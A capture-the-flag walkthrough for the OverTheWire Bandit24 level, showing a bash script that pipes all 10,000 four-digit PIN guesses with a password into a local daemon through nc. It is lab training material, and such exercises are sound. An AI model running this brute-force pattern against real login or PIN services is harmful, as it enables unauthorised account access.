## Goal

A daemon is listening on port `30002`. It provides the Bandit25 password when we submit the Bandit24 password along with a secret 4-digit PIN.

There are 10,000 possible PIN combinations, from `0000` to `9999`. We need to use brute force to find the correct PIN.

### Step 1: Login to Bandit24

First, I logged into the Bandit24 account and read the challenge goal.

```bash
ssh bandit24@bandit.labs.overthewire.org -p 2220
```

### Step 2: Create a Bash Script

I created a temporary Bash file to automate the brute-force process.

```bash
nano /tmp/brute.sh
```

Inside the file, I wrote:

```bash
#!/bin/bash

password="YOUR_BANDIT24_PASSWORD"

for pin in $(seq -w 0 9999)
do
    echo "$password $pin"
done | nc localhost 30002
```

**Explanation:**
- `password` stores the current Bandit24 password.
- `seq -w 0 9999` generates all 10,000 possible 4-digit PINs.
- The `for` loop tries every PIN.
- `echo` combines the password and PIN.
- `nc localhost 30002` sends all attempts to the daemon using a single connection.

### Step 3: Give Execution Permission and Run the Script

First, I gave execution permission to the Bash file.

```bash
chmod +x /tmp/brute.sh
```

Then, I executed it:

```bash
/tmp/brute.sh
```

After the brute-force process completed, the daemon returned the Bandit25 password.
